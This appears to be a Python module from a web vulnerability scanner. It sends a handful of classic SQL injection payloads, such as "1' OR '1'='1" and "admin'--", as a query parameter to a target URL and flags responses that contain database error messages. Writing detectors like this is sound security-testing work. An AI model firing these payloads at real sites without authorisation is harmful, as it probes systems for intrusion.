from ..request_handler import fetch
import re

SQL_ERRORS = [
    'you have an error in your sql syntax',
    'warning: mysql',
    'unclosed quotation mark after the character string',
    'quoted string not properly terminated',
    'sqlite error',
]

payloads = ["'", "", "1' OR '1'='1", "admin'--", "') OR ('1'='1"]

def test_sql_injection(url):
    results = []
    for p in payloads:
        # Try as query param "q"
        r = fetch(url, params={'q': p})
        if r and r.text:
            lower = r.text.lower()
            if any(err in lower for err in SQL_ERRORS):
                results.append({'payload': p, 'evidence_snippet': snippet(lower, SQL_ERRORS)})
    return results

def snippet(text, errors):
    for e in errors:
        if e in text:
            idx = text.index(e)
            return text[idx:idx+200]
    return ''
